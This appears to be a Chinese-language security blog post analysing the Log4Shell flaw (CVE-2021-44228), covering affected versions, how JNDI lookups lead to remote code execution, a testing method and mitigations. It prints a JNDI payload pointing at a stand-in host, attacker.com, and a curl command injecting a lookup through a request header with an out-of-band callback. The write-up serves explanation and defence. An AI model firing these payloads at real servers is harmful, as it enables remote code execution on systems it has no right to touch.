---
title: "Log4Shell (CVE-2021-44228) 分析"
date: 2026-06-03
tags: ["CVE", "RCE", "Java", "Log4j"]
categories: ["vulns"]
draft: false
---

## 漏洞概覽

| 項目 | 內容 |
|------|------|
| CVE | CVE-2021-44228 |
| 影響元件 | Apache Log4j 2.0-beta9 ~ 2.14.1 |
| 漏洞類型 | Remote Code Execution (RCE) |
| CVSS | 10.0 (Critical) |
| 修補版本 | Log4j 2.15.0+ |

## 漏洞原理

Log4j 的 Message Lookup 功能支援 JNDI（Java Naming and Directory Interface）查詢。當應用程式記錄含有惡意字串的使用者輸入時，Log4j 會主動對外發出 LDAP 請求。

```
${jndi:ldap://attacker.com/exploit}
```

流程：

1. 攻擊者注入 payload 到任何被 log 的欄位（User-Agent、X-Forwarded-For 等）
2. Log4j 解析 `${jndi:ldap://...}` 並發出 LDAP 查詢
3. LDAP 回應指向攻擊者控制的 Java class
4. 受害主機下載並執行惡意 class → RCE

## 測試方法

```bash
# 使用 Burp Collaborator 或 interactsh 監聽 DNS/HTTP callback
curl -H 'X-Api-Version: ${jndi:ldap://your-interactsh-url/test}' \
  http://target.com/
```

## 修補方式

1. 升級至 Log4j 2.17.1+（最終修補版）
2. 設定 `log4j2.formatMsgNoLookups=true`（部分版本仍有繞過）
3. WAF 規則過濾 `${jndi:` 字串（治標不治本）

## 參考資源

- [官方公告](https://logging.apache.org/log4j/2.x/security.html)
- [LunaSec 技術分析](https://www.lunasec.io/docs/blog/log4j-zero-day/)
